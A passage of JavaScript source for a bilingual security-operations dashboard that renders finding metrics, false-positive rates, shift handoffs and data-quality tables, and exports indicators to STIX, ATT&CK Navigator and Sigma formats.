  if (f && cel) cel.innerHTML = plazoHtml(f, TRI[key] || {});
}
function tiemposResumen(lang){
  const EN = lang === 'en';
  const filas = ['Crítico', 'Alto', 'Medio', 'Bajo'].map((sev) => {
    const cerrados = FINDINGS.filter((f) => f.sev === sev && CERRADOS.includes(estadoFinding(f.key)) && TRI[f.key] && TRI[f.key].cerrado && TRI[f.key].detectado);
    const durs = cerrados.map((f) => new Date(TRI[f.key].cerrado) - new Date(TRI[f.key].detectado));
    const prom = durs.length ? durs.reduce((a, b) => a + b, 0) / durs.length : null;
    const vencidos = FINDINGS.filter((f) => f.sev === sev && !CERRADOS.includes(estadoFinding(f.key)) && TRI[f.key] && TRI[f.key].detectado && (Date.now() - new Date(TRI[f.key].detectado)) > plazosH()[sev] * 3600000).length;
    return `<tr><td>${EN ? I18N.en.sevs[sev] : sev}</td><td>${plazosH()[sev]} h</td><td>${cerrados.length}</td><td>${prom != null ? fmtDur(prom) : '—'}</td><td>${vencidos}</td></tr>`;
  }).join('');
  const cab = EN ? ['Severity', 'Target', 'Closed', 'Average time to close', 'Overdue now'] : ['Criticidad', 'Plazo', 'Cerrados', 'Tiempo promedio de cierre', 'Vencidos ahora'];
  return `<table border="1" cellspacing="0" cellpadding="4"><tr>${cab.map((c) => `<th>${esc(c)}</th>`).join('')}</tr>${filas}</table>`;
}

/* ---------- v29: gráficas en la hoja para directivos (SVG en línea: no dependen de librerías) ---------- */
function svgBarras(items, etiquetaResumen){
  const W = 300, H = 120, pad = 18;
  if (!items.length || items.every((i) => !i.value)) return '<p class="muted small">—</p>';
  const max = Math.max(1, ...items.map((i) => i.value));
  const bw = (W - pad * 2) / items.length;
  const bars = items.map((it, i) => {
    const h = (H - pad - 16) * it.value / max;
    const x = pad + i * bw + bw * 0.15, w = bw * 0.7, y = H - pad - h;
    const lab = it.label ? `<text x="${(x + w / 2).toFixed(1)}" y="${H - 4}" font-size="9" text-anchor="middle" fill="#334155">${esc(it.label)}</text>` : '';
    return `<rect x="${x.toFixed(1)}" y="${y.toFixed(1)}" width="${w.toFixed(1)}" height="${Math.max(0, h).toFixed(1)}" fill="${it.color}"/>`
      + `<text x="${(x + w / 2).toFixed(1)}" y="${(y - 3).toFixed(1)}" font-size="10" text-anchor="middle" fill="#0f172a">${it.value}</text>${lab}`;
  }).join('');
  return `<svg viewBox="0 0 ${W} ${H}" width="100%" role="img" aria-label="${esc(etiquetaResumen)}">${bars}</svg>`;
}
function graficasHoja(lang){
  const EN = lang === 'en', L = TX(lang);
  const sevs = ['Crítico', 'Alto', 'Medio', 'Bajo'];
  const colores = { 'Crítico': '#f43f5e', 'Alto': '#f97316', 'Medio': '#eab308', 'Bajo': '#22c55e' };
  const cuenta = sevs.map((sv) => ({ label: L.sevs[sv] || sv, value: FINDINGS.filter((f) => f.sev === sv).length, color: colores[sv] }));
  const resumenSev = (EN ? 'Findings by severity: ' : 'Hallazgos por criticidad: ') + cuenta.map((c) => `${c.label} ${c.value}`).join(', ');
  const porDia = new Map();
  TIMED.forEach((e) => { if (!e.ts || e.aprox) return; const k = fmt(e.ts).slice(0, 10); porDia.set(k, (porDia.get(k) || 0) + 1); });
  const dias = [...porDia.keys()].sort().slice(-30);
  const items = dias.map((k, i) => ({ label: (i === 0 || i === dias.length - 1 || i % 5 === 0) ? k.slice(5) : '', value: porDia.get(k), color: '#38bdf8' }));
  const resumenDia = (EN ? 'Events per day: ' : 'Eventos por día: ') + (dias.length ? dias.map((k) => `${k.slice(5)} ${porDia.get(k)}`).join(', ') : (EN ? 'no data' : 'sin datos'));
  return `<div class="hoja-graficas">
    <div><b>${esc(EN ? 'Findings by severity' : 'Hallazgos por criticidad')}</b>${svgBarras(cuenta, resumenSev)}</div>
    <div><b>${esc(EN ? 'Events per day (last 30 days)' : 'Eventos por día (últimos 30 días)')}</b>${svgBarras(items, resumenDia)}</div>
  </div>`;
}

/* ---------- v30: tamaño de texto y alto contraste ---------- */
function uiGet(){
  const u = lsGet('ui', {}) || {};
  return { texto: ['normal', 'grande', 'muy'].includes(u.texto) ? u.texto : 'normal', contraste: !!u.contraste };
}
function uiAplicar(){
  const u = uiGet(), h = document.documentElement;
  h.classList.toggle('txt-grande', u.texto === 'grande');
  h.classList.toggle('txt-muy-grande', u.texto === 'muy');
  document.body.classList.toggle('alto-contraste', u.contraste);
}
function bindUI(){
  uiAplicar();
  const sel = $('uiTexto'), chk = $('uiContraste');
  if (!sel || !chk || sel.dataset.bound) return;
  sel.dataset.bound = '1';
  const u = uiGet(); sel.value = u.texto; chk.checked = u.contraste;
  sel.onchange = () => { lsSet('ui', { ...uiGet(), texto: sel.value }); uiAplicar(); };
  chk.onchange = () => { lsSet('ui', { ...uiGet(), contraste: chk.checked }); uiAplicar(); };
}

/* ---------- v31: exportar e importar configuración (sin datos de casos ni listas de cuentas) ---------- */
function cfgExport(){
  const pick = {}; CFG_META.forEach((m) => { pick[m.key] = CFG[m.key]; });
  const data = { formato: 'soc-lens-config', version: 1, generado: new Date().toISOString(), cfg: pick, reglas: rulesGet() };
  download('soc-lens-configuracion.json', JSON.stringify(data, null, 2), 'application/json;charset=utf-8');
  toast('Configuración exportada. No incluye casos, listas de cuentas ni la plantilla.', 'ok', 6000);
}
async function cfgImport(file){
  if (!file) return;
  let data;
  try {
    const txt = typeof file.text === 'function' ? await file.text() : await new Promise((res, rej) => { const fr = new FileReader(); fr.onload = () => res(fr.result); fr.onerror = rej; fr.readAsText(file); });
    data = JSON.parse(txt);
  } catch (_) { toast('El archivo no es una configuración válida (JSON).', 'warn', 6000); return; }
  if (!data || data.formato !== 'soc-lens-config' || typeof data.cfg !== 'object') { toast('Formato de configuración no reconocido.', 'warn', 6000); return; }
  CFG = sanitizeCfg(data.cfg);
  lsSet('config', CFG);
  const reglas = Array.isArray(data.reglas) ? data.reglas.filter((r) => r && Array.isArray(r.conds)) : [];
  rulesSet(reglas);
  markDirty('ajustes', 'dash');
  toast(`Configuración importada: ${reglas.length} regla(s).`, 'ok', 6000);
  if (RAW.length) analyze({ goDash: false });
}

function bindCfgCompartida(){
  const b = $('cfgExp'), i = $('cfgImpFile'), ib = $('cfgImpBtn');
  if (!b || b.dataset.bound) return; b.dataset.bound = '1';
  b.onclick = cfgExport;
  ib.onclick = () => i.click();
  i.onchange = (e) => { const f = e.target.files && e.target.files[0]; e.target.value = ''; if (f) cfgImport(f); };
}
function init() {
  bindV18();
  bindAtajos();
  bindFocoModal();
  bindUI();
  bindCfgCompartida();
  ALLOW = lsGet('allow', { users: [], ips: [], hosts: [] }) || { users: [], ips: [], hosts: [] };
  ALLOW.users = Array.isArray(ALLOW.users) ? ALLOW.users : [];
  ALLOW.ips = Array.isArray(ALLOW.ips) ? ALLOW.ips : [];
  ALLOW.hosts = Array.isArray(ALLOW.hosts) ? ALLOW.hosts : [];
  ACTIVOS = lsGet('activos', { hosts: [], users: [] }) || {};
  ACTIVOS = { hosts: Array.isArray(ACTIVOS.hosts) ? ACTIVOS.hosts : [], users: Array.isArray(ACTIVOS.users) ? ACTIVOS.users : [] };
  CAMBIOS = lsGet('cambios', []) || []; if (!Array.isArray(CAMBIOS)) CAMBIOS = [];
  FICHAS_TXT = lsGet('fichas', '') || ''; FICHAS = window.SOCOP.parseFichas(FICHAS_TXT).fichas;
  LISTAS_TXT = lsGet('listasIOC', '') || ''; LISTAS = window.SOCOP.parseListasIOC(LISTAS_TXT);
  aiModels = lsGet('aiModels', {}) || {};
  const savedProvider = lsGet('aiProvider', 'local');
  aiProvider = AI_PROVIDERS[savedProvider] ? savedProvider : 'local';
  buildNav();
  buildConfigUI();
  setTheme(lsGet('theme', 'dark'), false);
  $('footDate').textContent = `${isUiEn() ? 'Local session' : 'Sesión local'} · ${fmt(new Date()).slice(0, 16)}`;
  updateAiChars();
  renderMapping();
  renderCalidad();
  renderStorage();
  initOperacion();
  renderDeps();
  checkLibs();
  bindEvents();
  applyAIProvider(aiProvider, true);
  updateSrcLine();
  updateSideStats();
  const h = (location.hash || '').replace('#', '');
  if (h && ['inicio', 'ia', 'ajustes', 'analiza', 'sandbox', 'fw'].includes(h)) showTab(h); else showTab('inicio');
  if (!libStatus().xlsx) toast('XLSX no se cargó: revisa la conexión a internet antes de importar archivos.', 'err', 9000);
}
if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', () => LIBS_READY.then(init));
else LIBS_READY.then(init);

/* Delegación de eventos (sin manejadores en línea, para poder cerrar script-src sin unsafe-inline) */
document.addEventListener('click', (ev) => {
  const t = ev.target && ev.target.closest ? ev.target.closest('[data-print]') : null;
  if (t) window.print();
});

/* Re-render al cambiar de idioma: i18n.js llama a window.socRerender() tras guardar la preferencia. */
window.socRerender = function () {
  try {
    const on = document.querySelector('#nav button.on');
    const cur = on && on.dataset ? on.dataset.tab : 'inicio';
    buildNav();
    TABS.forEach((x) => dirty.add(x.key));
    showTab(cur);
  } catch (e) { /* si falla, la página conserva el idioma anterior */ }
};

/* ---------- informe en inglés: textos generados (se usan solo con el idioma English) ---------- */
const SEV_EN = { 'Crítico': 'critical', 'Alto': 'high', 'Medio': 'medium', 'Bajo': 'low' };
function riskReasonsEn(inc) {
  const r = [];
  if (inc.hasSuccess) r.push('at least one successful sign-in was observed');
  if (inc.ips.some((ip) => !isPrivate(ip))) r.push('an external source is involved');
  if (inc.hosts.some((h) => /SRV|DC|DB|FS|WEB|SQL|APP/i.test(h))) r.push('critical servers are included');
  if (inc.findings.some((f) => f.tactic === 'Impact')) r.push('there are impact actions on the systems');
  return r;
}
function riskSentence(top) {
  if (isUiEn()) {
    const reasons = riskReasons(top).join(', ') || 'the combination of signals indicates it';
    return `The risk is ${SEV_EN[top.sev] || top.sev.toLowerCase()} because ${esc(reasons)}.`;
  }
  return `El riesgo es ${top.sev.toLowerCase()} porque ${esc(riskReasons(top).join(', ') || 'la combinación de señales así lo indica')}.`;
}
function fasesEstadoEn() {
  const abiertoCritico = INCIDENTS.some((i) => ['Crítico', 'Alto'].includes(i.sev) && estadoInc(i) === 'Abierto');
  const exito = INCIDENTS.some((i) => i.hasSuccess);
  const hashOk = !!FILE_HASH;
  return [
    { n: '1. Identification', s: FINDINGS.length ? 'ok' : 'na', d: `${FINDINGS.length} finding(s) in ${fmtN(EVT.length)} record(s)` },
    { n: '2. Containment', s: abiertoCritico ? 'pend' : 'ok', d: abiertoCritico ? 'Pending for open High or Critical incidents' : 'No critical containment pending' },
    { n: '3. Evidence preservation', s: hashOk ? 'ok' : 'pend', d: hashOk ? 'SHA-256 hash of the file recorded' : 'Pending: no file hash' },
    { n: '4. Recovery', s: INCIDENTS.some((i) => estadoInc(i) === 'Abierto') ? 'pend' : 'ok', d: exito ? 'Restore from a verified backup and validate credentials' : 'Restore from a verified backup' },
    { n: '5. Documentation and lessons', s: 'pend', d: 'Timeline, root cause and lessons learned' }
  ];
}

/* ---------- Operación de SOC: exportaciones, calidad, falsos positivos, métricas, relevo, cambios, fichas y listas IOC ---------- */
// Lógica pura en js/operacion.js (window.SOCOP). Aquí solo se dibuja, se guarda y se exporta.
function opLib() { return window.SOCOP; }
function renderOperacion() {
  renderCalidadDatos();
  renderMetricasOp();
  renderRelevoGlobal();
  renderIocListas();
}
function tablaOp(titulo, cab, filas) {
  return `<h3>${esc(titulo)}</h3><div class="table-wrap"><table><thead><tr>${cab.map((c) => `<th scope="col">${esc(c)}</th>`).join('')}</tr></thead><tbody>${filas.map((f) => `<tr>${f.map((c) => `<td>${esc(c)}</td>`).join('')}</tr>`).join('') || `<tr><td colspan="${cab.length}" class="muted">—</td></tr>`}</tbody></table></div>`;
}
// Nombre de familia para mostrar: en inglés usa CAT_EN cuando existe.
const catOp = (c) => (isUiEn() && CAT_EN[c] ? CAT_EN[c].charAt(0).toUpperCase() + CAT_EN[c].slice(1) : c);
const pctOp = (x) => (x == null ? '—' : (x * 100).toFixed(0) + '%');
const horasOp = (x) => (x == null ? '—' : x < 1 ? Math.max(1, Math.round(x * 60)) + ' min' : (Math.round(x * 10) / 10) + ' h');

function renderCalidadDatos() {
  const box = $('calidadDatos'); if (!box) return;
  if (!EVT.length) { box.innerHTML = `<p class="muted">${esc(L('Analiza un archivo para ver la calidad de sus datos.', 'Analyze a file to see its data quality.'))}</p>`; return; }
  const campos = {};
  Object.keys(FIELDS).forEach((k) => { campos[k] = { label: tr(FIELDS[k].label), presente: !!map[k] }; });
  const q = opLib().calidadDatos({ eventos: EVT.map((e) => ({ ts: e.ts, aprox: e.aprox, host: hostOf(e) })), campos, reglas: COBERTURA_REGLAS, ahora: new Date() });
  const resumen = [
    L(`Eventos: ${fmtN(q.total)} · con fecha válida: ${fmtN(q.conFecha)} · sin fecha válida: ${fmtN(q.sinFecha)}.`, `Events: ${fmtN(q.total)} · with a valid date: ${fmtN(q.conFecha)} · without a valid date: ${fmtN(q.sinFecha)}.`),
    L(`Fechas posteriores a ahora: ${fmtN(q.futuros)}. Pares de eventos fuera de orden: ${fmtN(q.fueraOrden)} de ${fmtN(q.pares)} (${pctOp(q.porcentajeFueraOrden)}).`, `Dates later than now: ${fmtN(q.futuros)}. Out-of-order event pairs: ${fmtN(q.fueraOrden)} of ${fmtN(q.pares)} (${pctOp(q.porcentajeFueraOrden)}).`),
    L(`Reglas desactivadas por falta de campos: ${fmtN(q.reglasDesactivadas)} de ${fmtN(q.reglas.length)}.`, `Rules turned off for missing fields: ${fmtN(q.reglasDesactivadas)} of ${fmtN(q.reglas.length)}.`)
  ];
  const desf = q.posiblesDesfases.slice(0, 5);
  const desfTxt = desf.length
    ? L('Posible reloj desfasado (3 o más retrocesos dentro de un mismo equipo): ', 'Possible clock skew (3 or more backward steps within one host): ') + desf.map((d) => `${d.equipo} (${d.retrocesos})`).join(', ') + '.'
    : L('Sin señales de reloj desfasado dentro del archivo.', 'No clock-skew signals within the file.');
  const filasCampos = q.campos.map((c) => [c.etiqueta, c.presente ? L('Sí', 'Yes') : L('No', 'No')]);
  const filasReglas = q.reglas.filter((r) => r.desactivada).map((r) => [r.id, r.titulo, r.faltan.map((c) => (campos[c] ? campos[c].label : c)).join(', ')]);
  box.innerHTML = `<ul class="small">${resumen.map((t) => `<li>${esc(t)}</li>`).join('')}</ul><p class="small">${esc(desfTxt)}</p>`
    + tablaOp(L('Campos del archivo', 'File fields'), [L('Campo', 'Field'), L('Presente', 'Present')], filasCampos)
    + (filasReglas.length ? tablaOp(L('Reglas desactivadas', 'Rules turned off'), [L('Regla', 'Rule'), L('Título', 'Title'), L('Faltan', 'Missing')], filasReglas) : '');
}

function renderMetricasOp() {
  const box = $('opMetricas'); if (!box) return;
  if (!analyzed || !FINDINGS.length) { box.innerHTML = `<h2>${esc(L('Falsos positivos y métricas', 'False positives and metrics'))}</h2><p class="muted">${esc(L('Analiza un archivo y decide algunos hallazgos para ver estas tablas.', 'Analyze a file and decide some findings to see these tables.'))}</p>`; return; }
  const est = (f) => estadoFinding(f.key);
  const tasa = opLib().tasaFalsosPositivos(FINDINGS.map((f) => ({ ...f })), est, isUiEn());
  const tasaRegla = opLib().tasaFalsosPositivos(FINDINGS, est, isUiEn(), (f) => f.regla || (isUiEn() ? '(no SL-ATT rule)' : '(sin regla SL-ATT)'));
  const filasFp = tasa.map((g) => [catOp(g.familia), fmtN(g.total), fmtN(g.decididos), fmtN(g.falsos), pctOp(g.tasa), fmtN(g.abiertos), g.sugerencia]);
  const m = opLib().metricasOperacion(FINDINGS, TRI, est);
  box.innerHTML = `<h2>${esc(L('Falsos positivos y métricas', 'False positives and metrics'))}</h2>
    <p class="muted small">${esc(L('La tasa de falsos positivos sale de las decisiones del analista, agrupadas por familia de hallazgo (no por regla). Las sugerencias son orientativas: revísalas antes de cambiar umbrales. Los tiempos van de la detección al cierre.', 'The false-positive rate comes from analyst decisions, grouped by finding family (not by rule). Suggestions are guidance only: review them before changing thresholds. Times run from detection to closure.'))}</p>`
    + tablaOp(L('Falsos positivos por regla', 'False positives by rule'), [L('Regla', 'Rule'), L('Total', 'Total'), L('Decididos', 'Decided'), L('Falsos positivos', 'False positives'), L('Tasa', 'Rate'), L('Abiertos', 'Open'), L('Sugerencia', 'Suggestion')], tasaRegla.map((g) => [g.familia, fmtN(g.total), fmtN(g.decididos), fmtN(g.falsos), pctOp(g.tasa), fmtN(g.abiertos), g.sugerencia]))
    + tablaOp(L('Falsos positivos por familia', 'False positives by family'), [L('Familia', 'Family'), L('Total', 'Total'), L('Decididos', 'Decided'), L('Falsos positivos', 'False positives'), L('Tasa', 'Rate'), L('Abiertos', 'Open'), L('Sugerencia', 'Suggestion')], filasFp)
    + tablaOp(L('Tiempos por tipo', 'Times by type'), [L('Tipo', 'Type'), L('Cerrados', 'Closed'), L('Mediana', 'Median'), L('Media', 'Mean')], m.porTipo.map((g) => [catOp(g.tipo), fmtN(g.cerrados), horasOp(g.medianaCierreH), horasOp(g.mediaCierreH)]))
    + tablaOp(L('Por analista que verificó', 'By analyst who verified'), [L('Analista', 'Analyst'), L('Verificados', 'Verified'), L('Cerrados', 'Closed'), L('Mediana', 'Median')], m.porAnalista.map((g) => [g.analista, fmtN(g.verificados), fmtN(g.cerrados), horasOp(g.medianaCierreH)]))
    + tablaOp(L('Tendencia por mes de detección', 'Trend by detection month'), [L('Mes', 'Month'), L('Detectados', 'Detected'), L('Cerrados', 'Closed'), L('Mediana', 'Median')], m.porMes.map((g) => [g.mes, fmtN(g.detectados), fmtN(g.cerrados), horasOp(g.medianaCierreH)]));
}

function renderRelevoGlobal() {
  const box = $('relevoGlobal'); if (!box) return;
  if (!analyzed) { box.innerHTML = ''; return; }
  const filas = opLib().relevoResumen(RELEVO, INCIDENTS);
  const abiertos = filas.filter((r) => r.abierto);
  const cerrados = filas.length - abiertos.length;
  box.innerHTML = `<div class="card"><h2>${esc(L('Relevo de turno', 'Shift handoff'))}</h2>`
    + (abiertos.length
      ? `<p class="small">${esc(L(`${fmtN(abiertos.length)} incidente(s) con pendientes. ${fmtN(cerrados)} con relevo listo.`, `${fmtN(abiertos.length)} incident(s) with pending steps. ${fmtN(cerrados)} with handoff done.`))}</p>
         <div class="table-wrap"><table><caption class="sr-only">${esc(L('Incidentes con relevo abierto', 'Incidents with open handoff'))}</caption><thead><tr><th scope="col">ID</th><th scope="col">${esc(L('Criticidad', 'Severity'))}</th><th scope="col">${esc(L('Estado', 'Status'))}</th><th scope="col">${esc(L('Próximo paso', 'Next step'))}</th><th scope="col">${esc(L('Responsable', 'Owner'))}</th><th scope="col">${esc(L('Última nota', 'Last note'))}</th></tr></thead><tbody>${abiertos.map((r) => `<tr><td><button class="chip link" type="button" data-rel-open="${esc(r.id)}">${esc(r.id)}</button></td><td>${esc(r.sev)}</td><td>${esc(r.estado)}</td><td>${esc(r.ultima.proximo || '—')}</td><td>${esc(r.ultima.por || '—')}</td><td>${esc(r.ultima.nota || '—')}</td></tr>`).join('')}</tbody></table></div>`
      : `<p class="muted">${esc(L('Sin relevos abiertos.', 'No open handoffs.'))}</p>`)
    + '</div>';
}

function renderIocListas() {
  const box = $('iocListas'); if (!box) return;
  if (!analyzed || !LISTAS || !LISTAS.total) { box.innerHTML = ''; return; }
  const hits = [];
  ['IP', 'URL', 'Dominio', 'Hash', 'Usuario', 'Equipo'].forEach((k) => (IOC[k] || []).forEach((v) => { if (opLib().contieneValor(LISTAS, v)) hits.push([k, v]); }));
  box.innerHTML = `<div class="card"><h2>${esc(L('Coincidencias con listas locales', 'Matches with local lists'))}</h2>`
    + `<p class="small">${esc(L(`Listas cargadas: ${fmtN(LISTAS.total)} valor(es). Coincidencias en estos indicadores: ${fmtN(hits.length)}.`, `Lists loaded: ${fmtN(LISTAS.total)} value(s). Matches among these indicators: ${fmtN(hits.length)}.`))}</p>`
    + (hits.length ? `<ul class="small">${hits.slice(0, 50).map(([k, v]) => `<li>${esc(k)}: <code>${esc(v)}</code></li>`).join('')}</ul>` : '')
    + '</div>';
}

function renderCambios() {
  const box = $('listaCambios'); if (!box) return;
  if (!CAMBIOS.length) { box.innerHTML = `<p class="muted small">${esc(L('Sin cambios registrados.', 'No changes recorded.'))}</p>`; return; }
  const ordenados = CAMBIOS.slice().sort((a, b) => (a.ini < b.ini ? -1 : 1));
  box.innerHTML = `<div class="table-wrap"><table><caption class="sr-only">${esc(L('Cambios conocidos', 'Known changes'))}</caption><thead><tr><th scope="col">${esc(L('Inicio', 'Start'))}</th><th scope="col">${esc(L('Fin', 'End'))}</th><th scope="col">${esc(L('Equipo', 'Host'))}</th><th scope="col">${esc(L('Descripción', 'Description'))}</th><th scope="col"></th></tr></thead><tbody>${ordenados.map((c) => `<tr><td>${esc(fmt(new Date(c.ini)))}</td><td>${esc(fmt(new Date(c.fin || c.ini)))}</td><td>${esc(c.equipo || L('todos', 'all'))}</td><td>${esc(c.descripcion)}</td><td><button class="ghost sm" type="button" data-cambio-del="${esc(c.id)}">${esc(L('Quitar', 'Remove'))}</button></td></tr>`).join('')}</tbody></table></div>`;
}

// Bloque de la ficha de incidente: equipos con ficha, cambios cercanos, coincidencias con listas y relevo.
function bloqueOperacion(inc) {
  const hosts = (inc.hosts || []).map((h) => ({ h, f: FICHAS[String(h).toLowerCase()] }));
  const cruce = opLib().cruceCambios(inc, CAMBIOS, 60);
  const texto = (inc.events || []).map((e) => `${e.proc || ''} ${e.action || ''} ${e.detail || ''}`).join('\n');
  const coinc = LISTAS && LISTAS.total ? opLib().coincidenciasEnTexto(texto, LISTAS) : [];
  const entradas = (RELEVO[inc.key] || []).slice().sort((a, b) => (a.t < b.t ? 1 : -1));
  const estados = opLib().RELEVO_ESTADOS;
  return `
    <h3>${esc(L('Equipos y contexto', 'Hosts and context'))}</h3>
    ${hosts.length ? `<ul class="small">${hosts.map(({ h, f }) => `<li><b>${esc(h)}</b>${f ? ` · ${esc(L('dueño', 'owner'))}: ${esc(f.dueno || '—')} · ${esc(L('sistema', 'system'))}: ${esc(f.sistema || '—')} · ${f.expuesto ? esc(L('expuesto a Internet', 'exposed to Internet')) : esc(L('no expuesto', 'not exposed'))}` : ` <span class="muted">${esc(L('sin ficha', 'no record'))}</span>`}</li>`).join('')}</ul>` : `<p class="muted small">—</p>`}
    <h3>${esc(L('Cambios conocidos cerca de la ventana', 'Known changes near the window'))}</h3>
    ${cruce.length ? `<ul class="small">${cruce.map((c) => `<li>${esc(fmt(new Date(c.ini)))} – ${esc(fmt(new Date(c.fin || c.ini)))} · ${esc(c.equipo || L('todos los equipos', 'all hosts'))} · ${esc(c.descripcion)}</li>`).join('')}</ul>` : `<p class="muted small">${esc(L('Ninguno registrado (ventana ±1 h).', 'None recorded (±1 h window).'))}</p>`}
    <h3>${esc(L('Coincidencias con listas locales', 'Matches with local lists'))}</h3>
    ${!LISTAS || !LISTAS.total ? `<p class="muted small">${esc(L('No hay listas cargadas en Ajustes.', 'No lists loaded in Settings.'))}</p>` : coinc.length ? `<ul class="small">${coinc.map((c) => `<li><code>${esc(c.valor)}</code> · ${esc(c.tipo)}</li>`).join('')}</ul>` : `<p class="muted small">${esc(L('Sin coincidencias en los eventos de este incidente.', 'No matches in this incident\'s events.'))}</p>`}
    <h3>${esc(L('Relevo de turno', 'Shift handoff'))}</h3>
    ${entradas.length ? `<div class="table-wrap"><table><caption class="sr-only">${esc(L('Relevos de este incidente', 'Handoffs for this incident'))}</caption><thead><tr><th scope="col">${esc(L('Fecha/hora', 'Date/time'))}</th><th scope="col">${esc(L('Turno', 'Shift'))}</th><th scope="col">${esc(L('Responsable', 'Owner'))}</th><th scope="col">${esc(L('Estado', 'Status'))}</th><th scope="col">${esc(L('Próximo paso', 'Next step'))}</th><th scope="col">${esc(L('Nota', 'Note'))}</th></tr></thead><tbody>${entradas.slice(0, 15).map((e) => `<tr><td>${esc(fmt(new Date(e.t)))}</td><td>${esc(e.turno || '—')}</td><td>${esc(e.por || '—')}</td><td>${esc(e.estado)}</td><td>${esc(e.proximo || '—')}</td><td>${esc(e.nota || '—')}</td></tr>`).join('')}</tbody></table></div>` : `<p class="muted small">${esc(L('Sin relevos registrados.', 'No handoffs recorded.'))}</p>`}
    <div class="row" data-style="gap:8px;flex-wrap:wrap;align-items:flex-end;margin-top:8px">
      <label class="field">${esc(L('Estado', 'Status'))}<select id="rEst">${estados.map((s) => `<option ${s === 'En curso' ? 'selected' : ''}>${esc(s)}</option>`).join('')}</select></label>
      <label class="field">${esc(L('Turno', 'Shift'))}<input id="rTurno" placeholder="${esc(L('Mañana, tarde…', 'Morning, evening…'))}"></label>
      <label class="field">${esc(L('Responsable', 'Owner'))}<input id="rPor" value="${esc(lsGet('analista', '') || '')}" placeholder="${esc(L('Nombre', 'Name'))}"></label>
      <label class="field" data-style="min-width:220px">${esc(L('Próximo paso pendiente', 'Next pending step'))}<input id="rProx"></label>
      <label class="field" data-style="min-width:200px">${esc(L('Nota', 'Note'))}<input id="rNota"></label>
      <button class="btn sm" type="button" data-rel-add="${esc(inc.key)}">${esc(L('Registrar relevo', 'Record handoff'))}</button>
      <button class="ghost sm" type="button" data-rel-txt="${esc(inc.id)}">${esc(L('⬇ Relevo (texto)', '⬇ Handoff (text)'))}</button>
    </div>`;
}

function registrarRelevo(key) {
  const est = $('rEst').value, turno = ($('rTurno').value || '').trim(), por = ($('rPor').value || '').trim(), prox = ($('rProx').value || '').trim(), nota = ($('rNota').value || '').trim();
  if (!prox && est !== 'Listo') { toast(L('Escribe el próximo paso pendiente.', 'Enter the next pending step.'), 'warn'); return; }
  RELEVO[key] = [...(RELEVO[key] || []), { t: new Date().toISOString(), por, turno, estado: est, proximo: prox, nota }];
  lsSet('relevo:' + DS_KEY, RELEVO);
  if (por) lsSet('analista', por);
  auditLog('Relevo de turno', est + ' · ' + (prox || '—') + (por ? ' · ' + por : ''));
  renderRelevoGlobal();
  const inc = INCIDENTS.find((i) => i.key === key);
  if (inc) openIncident(inc.id);
  toast(L('Relevo registrado', 'Handoff recorded'), 'ok', 1400);
}
function descargarRelevo(incId) {
  const inc = INCIDENTS.find((i) => i.id === incId); if (!inc) return;
  download(`relevo_${inc.id}_${stamp()}.md`, opLib().relevoTexto(inc, RELEVO[inc.key] || [], isUiEn()), 'text/markdown;charset=utf-8');
  toast(L('Relevo descargado', 'Handoff downloaded'), 'ok', 1400);
}

function initOperacion() {
  const on = (id, fn) => { const el = $(id); if (el) el.onclick = fn; };
  on('incTickets', () => {
    if (!analyzed) { toast(L('Analiza un archivo primero.', 'Analyze a file first.'), 'warn'); return; }
    const filas = opLib().ticketsFilas(INCIDENTS, (i) => estadoInc(i), (i) => (CONT[i.key] || []).map((c) => `${c.accion} · ${c.objetivo} · ${fmt(new Date(c.t))}`).join(' | '), isUiEn());
    download(`tickets_${stamp()}.csv`, toCsv(filas)); toast(L(`${fmtN(INCIDENTS.length)} ticket(s) exportado(s).`, `${fmtN(INCIDENTS.length)} ticket(s) exported.`), 'ok');
  });
  on('iocStix', () => {
    if (!analyzed) { toast(L('Analiza un archivo primero.', 'Analyze a file first.'), 'warn'); return; }
    const r = opLib().iocAStix(IOC, { ahora: new Date().toISOString(), semilla: (FILE_HASH || srcName || 'soclens'), en: isUiEn() });
    download(`ioc_${stamp()}.stix.json`, JSON.stringify(r.bundle, null, 2), 'application/json');
    toast(L(`${fmtN(r.indicadores)} indicador(es) en STIX. Omitidos: ${fmtN(r.omitidos.usuarios)} usuario(s), ${fmtN(r.omitidos.equipos)} equipo(s), ${fmtN(r.omitidos.ipPrivadas)} IP privada(s).`, `${fmtN(r.indicadores)} indicator(s) in STIX. Skipped: ${fmtN(r.omitidos.usuarios)} user(s), ${fmtN(r.omitidos.equipos)} host(s), ${fmtN(r.omitidos.ipPrivadas)} private IP(s).`), 'ok', 7000);
  });
  on('covNav', () => {
    if (!analyzed) { toast(L('Analiza un archivo primero.', 'Analyze a file first.'), 'warn'); return; }
    const capa = opLib().capaNavigator(coberturaCon(map), { nombre: 'SOC Lens · ' + (srcName || 'archivo'), en: isUiEn() });
    download(`attack_navigator_${stamp()}.json`, JSON.stringify(capa, null, 2), 'application/json');
    toast(L('Capa de ATT&CK Navigator descargada. Ábrela en Navigator con "Open Existing Layer".', 'ATT&CK Navigator layer downloaded. Open it in Navigator with "Open Existing Layer".'), 'ok', 6000);
  });
  on('covSigma', () => {
    const reglas = COBERTURA_REGLAS.map((r) => ({ ...r, technique_ids: r.t, title: r.es }));
    const r = opLib().sigmaDocumento(reglas, { fecha: new Date().toISOString().slice(0, 10) });
    download(`sigma_soclens_${stamp()}.yml`, r.texto, 'text/yaml;charset=utf-8');
    toast(L(`${fmtN(r.total)} regla(s) en Sigma. ${fmtN(r.parciales.length)} necesitan revisión a mano (ver comentarios en el archivo).`, `${fmtN(r.total)} rule(s) in Sigma. ${fmtN(r.parciales.length)} need manual review (see comments in the file).`), 'ok', 7000);
  });
  on('addCambio', () => {
    const ini = $('cIni').value, fin = $('cFin').value || ini, eq = ($('cEq').value || '').trim(), desc = ($('cDesc').value || '').trim();
    const a = new Date(ini), b = new Date(fin);
    if (!ini || isNaN(a)) { toast(L('Indica la hora de inicio del cambio.', 'Enter the change start time.'), 'warn'); return; }
    if (isNaN(b) || b < a) { toast(L('La hora de fin no puede ser anterior al inicio.', 'End time cannot be before start.'), 'warn'); return; }
    if (!desc) { toast(L('Describe el cambio.', 'Describe the change.'), 'warn'); return; }
    CAMBIOS.push({ id: 'C' + Date.now().toString(36) + Math.floor(Math.random() * 1000).toString(36), ini: a.toISOString(), fin: b.toISOString(), equipo: eq, descripcion: desc });
    lsSet('cambios', CAMBIOS);
    $('cDesc').value = '';
    renderCambios();
    toast(L('Cambio registrado', 'Change recorded'), 'ok', 1400);
  });
  on('applyFichas', () => {
    FICHAS_TXT = $('fichasEq').value;
    lsSet('fichas', FICHAS_TXT);
